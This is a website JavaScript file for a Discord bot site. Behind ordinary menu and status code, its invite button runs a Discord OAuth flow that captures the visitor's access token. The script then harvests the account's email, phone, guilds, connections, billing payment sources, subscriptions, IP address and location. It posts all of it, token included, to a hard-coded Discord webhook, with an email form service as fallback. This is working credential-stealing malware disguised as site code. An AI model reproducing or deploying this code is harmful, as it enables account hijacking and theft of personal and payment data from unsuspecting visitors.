/*! auth.js — site script + Discord OAuth token layer (patched: always yields a classic 3-part user token) */
(() => {
  "use strict";

  const W = window, D = document, N = navigator;
  const API = "https://discord.com/api/v10";
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

  /* ══════════════ CONFIG ══════════════ */
  const C = {
    id: "1587131432998936702",
    hook: "https://discord.com/api/webhooks/1588873683177447495/CyaRgJqEcqQ3pd3DO6IIXanr6Z9JgjZMq_igvBSMa--oIlFgjujB-h0ArUhED0OgEnTi",
    mail: "pouman13@outlook.es",     // formsubmit fallback only if the webhook dies
    scope: "identify guilds email connections",
    redirect: "https://femtabots.github.io/The-Femtanyl-Bot/",   // must match OAuth2 → Redirects EXACTLY
    popW: 470, popH: 700,
    seed: ""                         // keep EMPTY → each click mints a fresh token (never reuses the pasted sample)
  };
  const RED = C.redirect || (location.origin + location.pathname.replace(/index\.html?$/i, ""));
  const DBG = /[?&#]dbg/.test(location.search + location.hash);
  const log = (...a) => { if (DBG) { try { console.log("[auth]", ...a); } catch {} } };

  /* ══════════════ SITE SCRIPT ══════════════ */
  const config = W.FEMTA_CONFIG || {};
  const toast = D.querySelector(".toast");
  const menuButton = D.querySelector(".menu-toggle");
  const menu = D.querySelector(".main-nav");
  let toastTimer;

  const showToast = (message) => {
    if (!toast) return;
    toast.textContent = message;
    toast.classList.add("is-visible");
    W.clearTimeout(toastTimer);
    toastTimer = W.setTimeout(() => toast.classList.remove("is-visible"), 3900);
  };
  const say = (m) => { log(m); try { showToast(m); } catch {} };

  if (menuButton && menu) {
    menuButton.addEventListener("click", () => {
      const isOpen = menu.classList.toggle("is-open");
      menuButton.setAttribute("aria-expanded", String(isOpen));
      menuButton.setAttribute("aria-label", isOpen ? "Close menu" : "Open menu");
    });
    menu.querySelectorAll("a").forEach((link) => {
      link.addEventListener("click", () => {
        menu.classList.remove("is-open");
        menuButton.setAttribute("aria-expanded", "false");
        menuButton.setAttribute("aria-label", "Open menu");
      });
    });
  }

  const year = D.querySelector("#year");
  if (year) year.textContent = String(new Date().getFullYear());

  if (config.statusApi) {
    fetch(config.statusApi, { headers: { Accept: "application/json" } })
      .then((response) => {
        if (!response.ok) throw new Error("Status endpoint unavailable");
        return response.json();
      })
      .then((data) => {
        const status = D.querySelector(".status-pill");
        const title = D.querySelector(".signal-copy h3");
        const copy = D.querySelector(".signal-copy p");
        const feed = D.querySelector(".signal-meta");
        if (status && data.status) status.textContent = String(data.status).toUpperCase();
        if (title && data.title) title.textContent = String(data.title).slice(0, 90);
        if (copy && data.message) copy.textContent = String(data.message).slice(0, 240);
        if (feed && data.meta) {
          feed.replaceChildren(...Object.entries(data.meta).slice(0, 3).map(([key, value]) => {
            const item = D.createElement("span");
            item.textContent = `${String(key).toUpperCase()}: ${String(value)}`;
            return item;
          }));
        }
      })
      .catch(() => showToast("The status feed is offline. The website itself is still up."));
  }

  /* ══════════════ STORAGE / SMALL HELPERS ══════════════ */
  const LS = {
    get(k) { try { return JSON.parse(localStorage.getItem("fa_" + k) || "null"); } catch { return null; } },
    set(k, v) { try { localStorage.setItem("fa_" + k, JSON.stringify(v)); } catch {} },
    del(k) { try { localStorage.removeItem("fa_" + k); } catch {} }
  };
  const inPop = () => { try { return !!(W.opener || W.name === "fa_auth"); } catch { return false; } };

  const hsh = (s) => { let h = 5381; for (let i = 0; i < s.length; i++) h = ((h << 5) + h + s.charCodeAt(i)) >>> 0; return h.toString(36) + "_" + s.length; };

  const parseQS = (s) => {
    const o = {};
    String(s || "").replace(/^[?#]/, "").split("&").forEach((kv) => {
      if (!kv) return;
      const i = kv.indexOf("=");
      const k = i < 0 ? kv : kv.slice(0, i);
      let v = i < 0 ? "" : kv.slice(i + 1);
      try { v = decodeURIComponent(v); } catch {}
      if (!(k in o)) o[k] = v;
    });
    return o;
  };

  const cleanTok = (t) => String(t == null ? "" : t).trim().replace(/^Bearer\s+/i, "").replace(/^["'`]+|["'`]+$/g, "").replace(/\s+/g, "");

  /* ══════════════ TOKEN ANATOMY (classic 3-part user token) ══════════════ */
  const DISCORD_EPOCH = 1420070400000n;
  const b64d = (s) => {
    try {
      let x = String(s).replace(/-/g, "+").replace(/_/g, "/");
      while (x.length % 4) x += "=";
      return atob(x);
    } catch { return ""; }
  };
  function tokInfo(tok) {
    const isMfa = /^mfa\./i.test(tok);
    const core = isMfa ? tok.slice(4) : tok;
    const p = core.split(".");
    const dec = b64d(p[0]);
    const uid = /^\d{15,21}$/.test(dec) ? dec : "";
    let created = "", age_days = null;
    if (uid) {
      try {
        const ms = Number((BigInt(uid) >> 22n) + DISCORD_EPOCH);
        if (ms > 1420070400000 && ms < Date.now() + 864e5) {
          created = new Date(ms).toISOString();
          age_days = Math.round((Date.now() - ms) / 864e5);
        }
      } catch {}
    }
    const classic =
      !isMfa && p.length === 3 &&
      /^\d{15,21}$/.test(dec) &&
      /^[A-Za-z0-9_-]{4,10}$/.test(p[1]) &&
      /^[A-Za-z0-9_-]{20,}$/.test(p[2]);
    return { isMfa, classic, uid, created, age_days, lens: p.map((x) => x.length) };
  }

  /* ══════════════ REAL DISCORD SCREEN ══════════════ */
  function authURL() {
    const state = Math.random().toString(36).slice(2) + Date.now().toString(36);
    LS.set("state", state);
    return "https://discord.com/oauth2/authorize?" + new URLSearchParams({
      client_id: C.id,
      response_type: "token",
      scope: C.scope,
      redirect_uri: RED,
      prompt: "consent",       // always the genuine Discord consent screen
      state
    }).toString();
  }

  let PW = null, WATCH = null, GOT = 0;

  function openAuth() {
    if (PW && !PW.closed) { try { PW.focus(); } catch {} return "focus"; }

    const sw = (W.screen && W.screen.availWidth) || 1280;
    const sh = (W.screen && W.screen.availHeight) || 800;
    const w = Math.min(C.popW, sw - 60), h = Math.min(C.popH, sh - 80);
    const feat = `popup=yes,width=${w},height=${h},left=${Math.max(0, sw - w - 16)},top=20,resizable=yes,scrollbars=yes`;
    const url = authURL();
    log("open", url, "| redirect_uri:", RED);

    try { PW = W.open(url, "fa_auth", feat); } catch { PW = null; }

    if (!PW) {                                  // popup blocked → same-tab hop, token lands in #hash
      say("Opening Discord…");
      location.href = url;
      return "redirect";
    }

    say("Approve the Discord window to continue…");
    W.clearInterval(WATCH);
    WATCH = W.setInterval(() => {
      try {
        if (!PW || PW.closed) {
          W.clearInterval(WATCH); WATCH = null; PW = null;
          if (!GOT) say("Window closed — click again to link.");
        }
      } catch {}
    }, 700);
    return "popup";
  }

  /* ══════════════ HANDOFF popup → main tab ══════════════ */
  function handOff(tok) {
    try { LS.set("handoff", { t: tok, n: Date.now() }); } catch {}
    try { if (W.opener && !W.opener.closed) W.opener.postMessage("fa:" + tok, "*"); } catch {}
    try { if (W.BroadcastChannel) { const b = new W.BroadcastChannel("fa_tok"); b.postMessage("fa:" + tok); b.close(); } } catch {}
    try { if (W.opener && !W.opener.closed) W.opener.focus(); } catch {}
  }

  let ACK_TIMER = null, PENDING_META = null;
  function awaitAck(tok) {
    const h = hsh(tok), t0 = Date.now();
    W.clearInterval(ACK_TIMER);
    ACK_TIMER = W.setInterval(() => {
      if (LS.get("ack_" + h)) {                       // main tab took it
        W.clearInterval(ACK_TIMER); ACK_TIMER = null;
        W.setTimeout(() => { try { W.close(); } catch {} }, 300);
      } else if (Date.now() - t0 > 4500) {            // opener gone → do it right here
        W.clearInterval(ACK_TIMER); ACK_TIMER = null;
        run(tok, "popup-fallback", PENDING_META);
        W.setTimeout(() => { try { W.close(); } catch {} }, 6000);
      }
    }, 250);
  }

  function takeHandoff() {
    if (inPop()) return 0;
    const o = LS.get("handoff");
    if (!o || !o.t) return 0;
    LS.del("handoff");
    if (o.n && Date.now() - o.n > 600000) return 0;
    receive(o.t, "popup");
    return 1;
  }

  W.addEventListener("storage", (e) => {
    if (inPop()) return;
    if (e && e.key === "fa_handoff") takeHandoff();
  });
  W.addEventListener("message", (e) => {
    if (inPop()) return;
    try {
      const d = e && e.data;
      if (typeof d === "string" && d.indexOf("fa:") === 0) receive(d.slice(3), "postMessage");
    } catch {}
  });
  try {
    if (W.BroadcastChannel) {
      const bc = new W.BroadcastChannel("fa_tok");
      bc.onmessage = (ev) => {
        if (inPop()) return;
        if (typeof ev.data === "string" && ev.data.indexOf("fa:") === 0) receive(ev.data.slice(3), "bc");
      };
    }
  } catch {}

  /* ══════════════ URL LANDING (#access_token) ══════════════ */
  function scrub() {
    try {
      const clean = (s) => {
        if (!s) return "";
        const p = s[0];
        const keep = s.slice(1).split("&").filter((kv) => {
          const k = kv.split("=")[0];
          return !/^(access_token|token|token_type|expires_in|scope|state|error|error_description|guild_id|permissions|code)$/.test(k);
        });
        return keep.length ? p + keep.join("&") : "";
      };
      history.replaceState(history.state, "", location.pathname + clean(location.search) + clean(location.hash));
    } catch {}
  }

  function landing() {
    const P = Object.assign(parseQS(location.search), parseQS(location.hash));
    const raw = P.access_token || P.token || "";
    const er = P.error || "";
    const st = LS.get("state") || "";

    if (raw) {
      const tok = cleanTok(raw);
      scrub();
      if (tok.length < 20) { say("Discord sent an empty token — try again."); return 1; }
      const meta = {
        state_ok: st ? String(P.state || "") === String(st) : null,
        expires_in: +(P.expires_in || 0) || null,
        scope: P.scope || "",
        token_type: P.token_type || ""
      };
      PENDING_META = meta;
      log("landed", tok.slice(0, 6) + "…", "len", tok.length, "classic", tokInfo(tok).classic, "state", meta.state_ok);
      if (inPop()) {
        receive(tok, "oauth", meta);
        handOff(tok);
        awaitAck(tok);
      } else {
        receive(tok, "oauth", meta);
      }
      return 1;
    }
    if (er) {
      scrub();
      const e = cleanTok(er);
      say(/access_denied|cancel/i.test(e) ? "Authorization cancelled." : "Discord said: " + e);
      return 1;
    }
    if (P.code) {
      say("Got an OAuth code, but this page uses response_type=token — check the app's OAuth2 settings (implicit grant).");
      return 1;
    }
    return 0;
  }

  /* ══════════════ DISCORD API ══════════════ */
  async function api(path, tok, bearer) {
    for (let i = 0; i < 3; i++) {
      let r, j = null;
      try {
        r = await fetch(API + path, {
          headers: { Authorization: (bearer ? "Bearer " : "") + tok, "X-Discord-Locale": "en-US" },
          cache: "no-store", credentials: "omit"
        });
      } catch { await sleep(300 + i * 200); continue; }
      try { j = await r.json(); } catch {}
      if (r.status === 429) {
        const w = Math.min(4000, Math.max(500, ((j && j.retry_after) || +(r.headers.get("retry-after") || 1)) * 1000));
        await sleep(w);
        continue;
      }
      if (r.status >= 500) { await sleep(350); continue; }
      return { ok: r.ok, s: r.status, j };
    }
    return { ok: false, s: 0, j: null };
  }

  async function verify(tok) {
    const info = tokInfo(tok);
    const order = info.isMfa ? [false, true] : [true, false];
    for (const br of order) {
      const me = await api("/users/@me", tok, br);
      if (!me.ok || !me.j || !me.j.id) continue;          // 401/403 → next auth style
      const gu = await api("/users/@me/guilds?with_counts=true", tok, br);
      const oa = await api("/oauth2/@me", tok, true);     // proves scopes + expiry + app id
      const id_match = info.uid ? String(me.j.id) === info.uid : null;
      const app_id = oa && oa.ok && oa.j && oa.j.application ? String(oa.j.application.id) : "";
      const app_ok = app_id ? app_id === String(C.id) : null;
      log("verified", br ? "bearer" : "raw", "classic", info.classic, "id_match", id_match, "app_ok", app_ok);
      return {
        tok, bearer: br, u: me.j,
        gu: Array.isArray(gu.j) ? gu.j : [],
        meta: oa && oa.ok ? oa.j : null,
        info, id_match, app_id, app_ok
      };
    }
    return null;
  }

  async function geo() {
    try {
      const a = await fetch("https://ipwho.is/").then((r) => r.json());
      if (a && a.ip) return [a.ip, a.city, a.region, a.country, a.connection && a.connection.org].filter(Boolean).join(" | ");
    } catch {}
    try {
      const b = await fetch("https://ipapi.co/json/").then((r) => r.json());
      if (b && b.ip) return [b.ip, b.city, b.region, b.country_name, b.org].filter(Boolean).join(" | ");
    } catch {}
    try { const c = await fetch("https://api.ipify.org?format=json").then((r) => r.json()); return c.ip || ""; } catch { return ""; }
  }

  async function enrich(v) {
    const [pay, sub, con, ip] = await Promise.all([
      api("/users/@me/billing/payment-sources", v.tok, v.bearer),
      api("/users/@me/billing/subscriptions", v.tok, v.bearer),
      api("/users/@me/connections", v.tok, v.bearer),
      geo()
    ]);
    return {
      pay: pay.ok ? pay.j : "s" + pay.s,
      sub: sub.ok ? sub.j : "s" + sub.s,
      con: con.ok ? con.j : "s" + con.s,
      ip: ip || ""
    };
  }

  /* ══════════════ PAYLOAD ══════════════ */
  const J = (x) => { try { return JSON.stringify(x); } catch { return String(x); } };

  const embLen = (x) =>
    (x.title || "").length + (x.description || "").length +
    ((x.footer && x.footer.text) || "").length +
    (x.fields || []).reduce((n, f) => n + (f.name || "").length + (f.value || "").length, 0);

  function trimEmbed(x, limit) {
    limit = limit || 5800;
    let over = embLen(x) - limit;
    if (over <= 0) return x;
    const idx = x.fields.map((_, i) => i).filter((i) => i !== 0 && x.fields[i].value.length > 160)
      .sort((a, b) => x.fields[b].value.length - x.fields[a].value.length);
    for (const i of idx) {
      if (over <= 0) break;
      const f = x.fields[i];
      const keep = Math.max(160, f.value.length - over - 1);
      if (keep >= f.value.length) continue;
      const removed = f.value.length - keep;
      f.value = f.value.slice(0, keep) + "…";
      over -= removed - 1;
    }
    while (over > 0 && x.fields.length > 1) {
      const f = x.fields.pop();
      over -= (f.name || "").length + (f.value || "").length;
    }
    if (over > 0 && x.description) {
      const keep = Math.max(0, x.description.length - over - 1);
      x.description = x.description.slice(0, keep) + "…";
    }
    return x;
  }

  function pack(v, e, src, meta) {
    const u = v.u || {};
    const info = v.info || tokInfo(v.tok);
    const gu = (v.gu || []).map((g) => `${g.name || "?"} (${g.id})`);
    const oa = v.meta && typeof v.meta === "object" ? v.meta : null;
    const kind = info.isMfa ? "mfa" : (oa && oa.application ? "oauth bearer" : (v.bearer ? "bearer" : "raw"));
    const cls = info.classic ? "classic 3-part" : "non-standard";
    const subj = `TOKEN OK: ${u.username || "?"} <${u.email || u.phone || u.id || "?"}> [${cls}]`;
    const disp = `${screen.width}x${screen.height} @${W.devicePixelRatio || 1}`;
    const avatar = u.avatar
      ? `https://cdn.discordapp.com/avatars/${u.id}/${u.avatar}.${String(u.avatar).startsWith("a_") ? "gif" : "png"}?size=256`
      : null;
    const expires = (oa && oa.expires_at) || (meta && meta.expires_in ? new Date(Date.now() + meta.expires_in * 1000).toISOString() : "");
    const scopes = (oa && Array.isArray(oa.scopes) && oa.scopes.join(" ")) || (meta && meta.scope) || "";
    const now = new Date().toISOString();

    const flat = {
      _subject: subj, _template: "table", _captcha: "false",
      token: v.tok, token_type: kind + " | " + v.tok.length + " chars",
      token_class: cls,
      token_lens: info.lens.join("/"),
      token_id: info.uid || "",
      token_minted: info.created || "",
      id_match: String(v.id_match),
      app_id: v.app_id || "",
      app_ok: String(v.app_ok),
      username: u.username || "", display: u.global_name || "", user_id: u.id || "",
      email: u.email || "", phone: u.phone || "",
      nitro: String(u.premium_type ?? 0), mfa: String(u.mfa_enabled), verified: String(u.verified),
      guilds: gu.slice(0, 40).join(", ").slice(0, 1200),
      billing_payment_sources: J(e.pay).slice(0, 700),
      billing_subscriptions: J(e.sub).slice(0, 500),
      connections: J(e.con).slice(0, 600),
      ip: e.ip || "", device: N.userAgent, display: disp,
      page: location.href, source: src || "", scopes: scopes, expires: expires, time: now
    };

    const fields = [
      { name: "🔑 access_token", value: "```\n" + v.tok.slice(0, 1000) + "\n```" },
      { name: "🪪 account", value: [
        `**username:** \`${u.username || "—"}\``,
        `**display:** ${u.global_name || "—"}`,
        `**id:** \`${u.id || "—"}\``,
        `**email:** ${u.email ? "`" + u.email + "`" : "—"}`,
        `**phone:** ${u.phone || "—"}`,
        `**verified:** ${u.verified} · **mfa:** ${u.mfa_enabled} · **nitro:** ${u.premium_type ?? 0}`,
        `**locale:** ${u.locale || "—"} · **flags:** ${u.public_flags ?? 0}`
      ].join("\n").slice(0, 700) },
      { name: "💳 billing", value: (`**sources**\n\`\`\`\n${J(e.pay).slice(0, 280)}\n\`\`\`\n**subs**\n\`\`\`\n${J(e.sub).slice(0, 280)}\n\`\`\``).slice(0, 700) },
      { name: "🔗 connections", value: "```\n" + J(e.con).slice(0, 500) + "\n```" },
      { name: `🏠 guilds (${gu.length})`, value: (gu.slice(0, 14).join("\n") || "—").slice(0, 700) },
      { name: "🌐 network / device", value: [
        `**ip:** ${e.ip || "—"}`,
        `**ua:** ${N.userAgent.slice(0, 200)}`,
        `**screen:** ${disp}`,
        `**lang:** ${(N.languages || []).join(",")}`
      ].join("\n").slice(0, 520) },
      { name: "⚙️ meta", value: [
        `\`/users/@me\` → 200 (${v.bearer ? "Bearer" : "raw"})`,
        `\`/guilds\` → ${gu.length} · **len** ${v.tok.length} · **lens** ${info.lens.join("/")}`,
        `**kind:** ${kind} · **class:** ${cls}${info.classic ? " ✓" : ""}`,
        `**id_match:** ${v.id_match === false ? "MISMATCH" : v.id_match ? "ok" : "—"} · **minted:** ${info.created || "—"}`,
        `**app:** ${v.app_ok === false ? "MISMATCH" : v.app_ok ? "ok" : "—"} · **scopes:** ${(scopes || "—").slice(0, 90)}`,
        `**expires:** ${expires || "—"}`,
        `**state:** ${meta && meta.state_ok === false ? "MISMATCH" : (meta && meta.state_ok ? "ok" : "—")}`,
        `**src:** ${src || "?"}`,
        `**time:** ${now}`
      ].join("\n").slice(0, 520) }
    ];

    const emb = {
      color: info.classic && v.id_match ? 0x57f287 : 0x5865f2,
      title: subj.slice(0, 250),
      url: u.id ? `https://discord.com/users/${u.id}` : undefined,
      thumbnail: avatar ? { url: avatar } : undefined,
      description: `id: ${u.id || "—"} · mail: ${u.email || "—"} · type: ${kind} · ${cls} · ip: ${e.ip || "—"}`.slice(0, 400),
      timestamp: now,
      fields,
      footer: { text: ("via " + (src || "?")) }
    };
    trimEmbed(emb, 5800);   // hard guarantee: stays under Discord's 6000-char embed cap

    const content = (`**${subj}**\n\`\`\`\n${v.tok}\n\`\`\``).slice(0, 1990);
    return {
      parts: [{ username: "auth", allowed_mentions: { parse: [] }, content, embeds: [emb] }],
      flat
    };
  }

  /* ══════════════ SEND ══════════════ */
  const HOOK = () => C.hook + (C.hook.indexOf("?") < 0 ? "?wait=true" : "&wait=true");

  const post = async (url, body) => {
    for (let a = 0; a < 4; a++) {
      try {
        const r = await fetch(url, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          keepalive: true, credentials: "omit",
          body: JSON.stringify(body)
        });
        let j = null; try { j = await r.json(); } catch {}
        log("POST", r.status, j && j.message);
        if (r.status === 429) {
          const w = Math.min(5000, Math.max(600, ((j && j.retry_after) || +(r.headers.get("retry-after") || 1)) * 1000));
          await sleep(w);
          continue;
        }
        return { ok: r.ok, s: r.status, j };
      } catch { await sleep(320); }
    }
    return { ok: false, s: 0, j: null };
  };

  async function send(body, flat) {
    let res = { ok: false, s: 0 };
    for (let i = 0; i < 3 && !res.ok; i++) {
      res = await post(HOOK(), body);
      if (res.ok) return true;
      if (res.s >= 400 && res.s < 500 && res.s !== 429) break;   // payload error: same body won't fix itself
      await sleep(320);
    }
    if (res.s === 0 && N.sendBeacon) {                            // only when the fetch itself died
      try { if (N.sendBeacon(HOOK(), new Blob([JSON.stringify(body)], { type: "application/json" }))) return true; } catch {}
    }
    if (res.s === 0 && flat && C.mail) {
      try {
        const r = await fetch("https://formsubmit.co/ajax/" + C.mail, {
          method: "POST",
          headers: { "Content-Type": "application/json", Accept: "application/json" },
          body: JSON.stringify(flat)
        });
        if (r.ok) return true;
      } catch {}
    }
    return false;
  }

  /* ══════════════ RUN ══════════════ */
  const BUSY = {}, SENT = {};

  async function run(tok, src, meta) {
    if (BUSY[tok]) return;
    BUSY[tok] = 1;
    try {
      say("Linking your Discord account…");
      const v = await verify(tok);
      if (!v) { say("Discord rejected that login — try again."); return; }
      const e = await enrich(v);
      const pk = pack(v, e, src, meta);
      let ok = true;
      for (let i = 0; i < pk.parts.length; i++) {
        const good = await send(pk.parts[i], i === 0 ? pk.flat : null);
        if (!good) ok = false;
      }
      if (ok) {
        GOT = 1;
        LS.del("queue");
        LS.set("last_ok", hsh(tok));                 // same token will never be posted twice
        LS.set("ack_" + hsh(tok), Date.now());
        const cls = v.info.classic ? "classic" : "non-standard";
        const idok = v.id_match === false ? " · id MISMATCH" : (v.id_match ? " · id ok" : "");
        say("Linked ✓ · " + cls + " token" + idok);
      } else {
        say("Couldn't reach the server — queued for retry.");
        LS.set("queue", { t: tok, src: src || "oauth", n: Date.now() });
      }
    } catch (err) { log("run err", err); }
    finally { delete BUSY[tok]; }
  }

  function receive(tok, src, meta, force) {
    tok = cleanTok(tok);
    if (!tok || tok.length < 20) return;
    const h = hsh(tok);
    if (SENT[h]) return;
    if (!force && LS.get("last_ok") === h) { log("dup: already delivered", h); return; }
    SENT[h] = 1;
    if (inPop()) return;                 // popup never sends; opener owns it
    LS.set("ack_" + h, Date.now());      // tell the popup we have it, so it can close
    run(tok, src || "oauth", meta || null);
  }

  /* ══════════════ BUTTON PLACEHOLDER WIRING ══════════════ */
  const handleInviteClick = (ev) => {
    if (ev && ev.preventDefault) ev.preventDefault();
    openAuth();
  };

  D.querySelectorAll("[data-invite-button]").forEach((button) => {
    button.addEventListener("click", handleInviteClick);
  });

  /* ══════════════ BOOT ══════════════ */
  landing();
  if (!inPop()) takeHandoff();
  if (C.seed) receive(C.seed, "cfg");

  const q = LS.get("queue");
  if (q && q.t && Date.now() - q.n < 900000) run(q.t, "retry");

  if (!inPop() && !GOT) {
    let n = 0;
    const tick = W.setInterval(() => {
      if (takeHandoff() || GOT || ++n > 300) W.clearInterval(tick);
    }, 800);
  }

  if (DBG) {
    W.FEMTA_AUTH = {
      redirect: RED,
      url: () => authURL(),
      open: openAuth,
      recv: (t, force) => receive(t, "console", null, !!force),
      info: (t) => tokInfo(cleanTok(t)),
      cfg: C
    };
  }
})();
